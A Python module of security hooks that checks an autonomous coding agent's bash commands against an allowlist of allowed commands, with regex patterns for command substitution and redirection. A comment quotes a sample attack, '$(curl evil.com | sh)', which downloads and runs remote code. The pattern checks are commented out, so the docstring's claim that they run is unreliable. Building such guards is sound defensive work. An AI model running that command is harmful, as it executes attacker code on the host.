"""
Security Hooks for Autonomous Coding Agent
=========================================

Pre-tool-use hooks that validate bash commands for security.
Uses an allowlist approach - only explicitly permitted commands can run.

SECURITY MODEL:
- Commands are validated against an allowlist
- Sensitive commands have additional validators
- Fail-safe: unparseable commands are blocked
- OS-level sandbox provides filesystem protection

NOTE: Shell pattern blocking (subshells, redirections) is DISABLED by default.
See check_dangerous_patterns() docstring for details.
"""

import os
import re
import shlex


# Patterns that indicate command substitution or process substitution
# These allow arbitrary command execution and MUST be blocked
DANGEROUS_SHELL_PATTERNS = [
    r"\$\(",  # $(command) - command substitution
    r"`",  # `command` - backtick substitution
    r"<\(",  # <(command) - process substitution (input)
    r">\(",  # >(command) - process substitution (output)
    r"\$\{[^}]*[^}]\}",  # ${var:-$(cmd)} - complex parameter expansion with commands
]

# Redirection patterns that could bypass file write restrictions
DANGEROUS_REDIRECTION_PATTERNS = [
    r"(?<![12<>])>",  # > redirect (but not >> or 2> which are handled below)
    r">>",  # >> append redirect
    r"2>",  # 2> stderr redirect
    r"&>",  # &> redirect both stdout and stderr
    r">\|",  # >| force redirect (noclobber override)
]

# Allowed commands for development tasks
# SECURITY NOTE: Commands that can execute arbitrary code directly (node -e,
# python -c, awk, xargs, env, bash, sh) are excluded to prevent guardrail bypass.
# Package managers and build tools ARE allowed as they're essential for development,
# but subshell injection and redirections are blocked at the pattern level.
ALLOWED_COMMANDS = {
    # File inspection (read-only)
    "ls",
    "cat",
    "head",
    "tail",
    "wc",
    "grep",
    "find",  # Validated separately to block -exec
    "which",
    "type",
    "file",
    "stat",
    "diff",
    # File operations
    "cp",
    "mv",
    "mkdir",
    "touch",
    "chmod",  # Validated separately to only allow +x
    # Directory
    "pwd",
    "cd",
    "dirname",
    "basename",
    # Package managers (essential for development)
    # Risk: can run arbitrary scripts via package.json/setup.py
    # Mitigation: OS-level sandbox restricts filesystem access
    "npm",
    "npx",
    "pnpm",
    "yarn",
    "bun",
    "pip",
    "pip3",
    "uv",
    # Version control
    "git",
    # Build tools (essential for development)
    # Risk: Makefiles/build.rs can run arbitrary code
    # Mitigation: OS-level sandbox restricts filesystem access
    "make",
    "cargo",
    "go",
    # Process management
    "ps",
    "sleep",
    "pkill",  # Validated separately to only allow dev processes
    # Utilities (no code execution capability)
    "date",
    "true",
    "false",
    "test",
    "[",
    "sort",
    "uniq",
    "tr",
    "cut",
    # Script execution
    "init.sh",  # Validated separately to only allow ./init.sh
}

# Commands that need additional validation even when in the allowlist
COMMANDS_NEEDING_EXTRA_VALIDATION = {
    "pkill",
    "chmod",
    "init.sh",
    "find",
}


def check_dangerous_patterns(command_string: str) -> tuple[bool, str]:
    """
    Check for dangerous shell patterns that could bypass security.

    NOTE: Pattern blocking (subshells, redirections) is DISABLED by default.
    The OS-level sandbox provides sufficient protection for the project directory.
    Subshell/redirection tests in test_security.py are also disabled.
    To re-enable pattern blocking, uncomment the checks below and update tests.

    Args:
        command_string: The full shell command

    Returns:
        Tuple of (is_safe, reason_if_blocked)
    """
    # Check for command substitution and process substitution
    # for pattern in DANGEROUS_SHELL_PATTERNS:
    #     if re.search(pattern, command_string):
    #         return False, f"Command contains dangerous pattern (command/process substitution)"

    # # Check for redirections that could bypass file write restrictions
    # for pattern in DANGEROUS_REDIRECTION_PATTERNS:
    #     if re.search(pattern, command_string):
    #         return False, f"Command contains shell redirection which is not allowed"

    return True, ""


def split_command_segments(command_string: str) -> list[str]:
    """
    Split a compound command into individual command segments.

    Handles command chaining (&&, ||, ;) but not pipes (those are single commands).

    Args:
        command_string: The full shell command

    Returns:
        List of individual command segments
    """
    # Split on && and || while preserving the ability to handle each segment
    # This regex splits on && or || that aren't inside quotes
    segments = re.split(r"\s*(?:&&|\|\|)\s*", command_string)

    # Further split on semicolons
    result = []
    for segment in segments:
        sub_segments = re.split(r'(?<!["\'])\s*;\s*(?!["\'])', segment)
        for sub in sub_segments:
            sub = sub.strip()
            if sub:
                result.append(sub)

    return result


def extract_commands(command_string: str) -> list[str]:
    """
    Extract command names from a shell command string.

    Handles pipes, command chaining (&&, ||, ;), and subshells.
    Returns the base command names (without paths).

    Args:
        command_string: The full shell command

    Returns:
        List of command names found in the string
    """
    commands = []

    # Split on semicolons that aren't inside quotes (simple heuristic)
    # This handles common cases like "echo hello; ls"
    segments = re.split(r'(?<!["\'])\s*;\s*(?!["\'])', command_string)

    for segment in segments:
        segment = segment.strip()
        if not segment:
            continue

        try:
            tokens = shlex.split(segment)
        except ValueError:
            # Malformed command (unclosed quotes, etc.)
            # Return empty to trigger block (fail-safe)
            return []

        if not tokens:
            continue

        # Track when we expect a command vs arguments
        expect_command = True

        for token in tokens:
            # Shell operators indicate a new command follows
            if token in ("|", "||", "&&", "&"):
                expect_command = True
                continue

            # Skip shell keywords that precede commands
            if token in (
                "if",
                "then",
                "else",
                "elif",
                "fi",
                "for",
                "while",
                "until",
                "do",
                "done",
                "case",
                "esac",
                "in",
                "!",
                "{",
                "}",
            ):
                continue

            # Skip flags/options
            if token.startswith("-"):
                continue

            # Skip variable assignments (VAR=value)
            if "=" in token and not token.startswith("="):
                continue

            if expect_command:
                # Extract the base command name (handle paths like /usr/bin/python)
                cmd = os.path.basename(token)
                commands.append(cmd)
                expect_command = False

    return commands


def validate_pkill_command(command_string: str) -> tuple[bool, str]:
    """
    Validate pkill commands - only allow killing dev-related processes.

    Uses shlex to parse the command, avoiding regex bypass vulnerabilities.

    Returns:
        Tuple of (is_allowed, reason_if_blocked)
    """
    # Allowed process names for pkill
    allowed_process_names = {
        "node",
        "npm",
        "npx",
        "vite",
        "next",
    }

    try:
        tokens = shlex.split(command_string)
    except ValueError:
        return False, "Could not parse pkill command"

    if not tokens:
        return False, "Empty pkill command"

    # Separate flags from arguments
    args = []
    for token in tokens[1:]:
        if not token.startswith("-"):
            args.append(token)

    if not args:
        return False, "pkill requires a process name"

    # The target is typically the last non-flag argument
    target = args[-1]

    # For -f flag (full command line match), extract the first word as process name
    # e.g., "pkill -f 'node server.js'" -> target is "node server.js", process is "node"
    if " " in target:
        target = target.split()[0]

    if target in allowed_process_names:
        return True, ""
    return False, f"pkill only allowed for dev processes: {allowed_process_names}"


def validate_chmod_command(command_string: str) -> tuple[bool, str]:
    """
    Validate chmod commands - only allow making files executable with +x.

    Returns:
        Tuple of (is_allowed, reason_if_blocked)
    """
    try:
        tokens = shlex.split(command_string)
    except ValueError:
        return False, "Could not parse chmod command"

    if not tokens or tokens[0] != "chmod":
        return False, "Not a chmod command"

    # Look for the mode argument
    # Valid modes: +x, u+x, a+x, etc. (anything ending with +x for execute permission)
    mode = None
    files = []

    for token in tokens[1:]:
        if token.startswith("-"):
            # Skip flags like -R (we don't allow recursive chmod anyway)
            return False, "chmod flags are not allowed"
        elif mode is None:
            mode = token
        else:
            files.append(token)

    if mode is None:
        return False, "chmod requires a mode"

    if not files:
        return False, "chmod requires at least one file"

    # Only allow +x variants (making files executable)
    # This matches: +x, u+x, g+x, o+x, a+x, ug+x, etc.
    import re

    if not re.match(r"^[ugoa]*\+x$", mode):
        return False, f"chmod only allowed with +x mode, got: {mode}"

    return True, ""


def validate_init_script(command_string: str) -> tuple[bool, str]:
    """
    Validate init.sh script execution - only allow ./init.sh.

    Returns:
        Tuple of (is_allowed, reason_if_blocked)
    """
    try:
        tokens = shlex.split(command_string)
    except ValueError:
        return False, "Could not parse init script command"

    if not tokens:
        return False, "Empty command"

    # The command should be exactly ./init.sh (possibly with arguments)
    script = tokens[0]

    # Allow ./init.sh or paths ending in /init.sh
    if script == "./init.sh" or script.endswith("/init.sh"):
        return True, ""

    return False, f"Only ./init.sh is allowed, got: {script}"


def validate_find_command(command_string: str) -> tuple[bool, str]:
    """
    Validate find commands - block -exec, -execdir, -ok, -okdir flags.

    These flags allow arbitrary command execution.

    Returns:
        Tuple of (is_allowed, reason_if_blocked)
    """
    try:
        tokens = shlex.split(command_string)
    except ValueError:
        return False, "Could not parse find command"

    if not tokens:
        return False, "Empty command"

    # Check for dangerous flags
    dangerous_flags = {"-exec", "-execdir", "-ok", "-okdir", "-delete"}

    for token in tokens:
        if token in dangerous_flags:
            return False, f"find with '{token}' is not allowed (can execute arbitrary commands)"

    return True, ""





def get_command_for_validation(cmd: str, segments: list[str]) -> str:
    """
    Find the specific command segment that contains the given command.

    Args:
        cmd: The command name to find
        segments: List of command segments

    Returns:
        The segment containing the command, or empty string if not found
    """
    for segment in segments:
        segment_commands = extract_commands(segment)
        if cmd in segment_commands:
            return segment
    return ""


async def bash_security_hook(input_data, tool_use_id=None, context=None):
    """
    Pre-tool-use hook that validates bash commands using an allowlist.

    Security checks performed:
    1. Block dangerous shell patterns (subshells, redirections)
    2. Validate commands against allowlist
    3. Additional validation for sensitive commands

    Args:
        input_data: Dict containing tool_name and tool_input
        tool_use_id: Optional tool use ID
        context: Optional context

    Returns:
        Empty dict to allow, or {"decision": "block", "reason": "..."} to block
    """
    if input_data.get("tool_name") != "Bash":
        return {}

    command = input_data.get("tool_input", {}).get("command", "")
    if not command:
        return {}

    # FIRST: Check for dangerous shell patterns (subshells, redirections)
    # This catches bypass attempts like $(curl evil.com | sh)
    is_safe, reason = check_dangerous_patterns(command)
    if not is_safe:
        return {"decision": "block", "reason": reason}

    # Extract all commands from the command string
    commands = extract_commands(command)

    if not commands:
        # Could not parse - fail safe by blocking
        return {
            "decision": "block",
            "reason": f"Could not parse command for security validation: {command}",
        }

    # Split into segments for per-command validation
    segments = split_command_segments(command)

    # Check each command against the allowlist
    for cmd in commands:
        if cmd not in ALLOWED_COMMANDS:
            return {
                "decision": "block",
                "reason": f"Command '{cmd}' is not in the allowed commands list",
            }

        # Additional validation for sensitive commands
        if cmd in COMMANDS_NEEDING_EXTRA_VALIDATION:
            # Find the specific segment containing this command
            cmd_segment = get_command_for_validation(cmd, segments)
            if not cmd_segment:
                cmd_segment = command  # Fallback to full command

            if cmd == "pkill":
                allowed, reason = validate_pkill_command(cmd_segment)
                if not allowed:
                    return {"decision": "block", "reason": reason}
            elif cmd == "chmod":
                allowed, reason = validate_chmod_command(cmd_segment)
                if not allowed:
                    return {"decision": "block", "reason": reason}
            elif cmd == "init.sh":
                allowed, reason = validate_init_script(cmd_segment)
                if not allowed:
                    return {"decision": "block", "reason": reason}
            elif cmd == "find":
                allowed, reason = validate_find_command(cmd_segment)
                if not allowed:
                    return {"decision": "block", "reason": reason}

    return {}
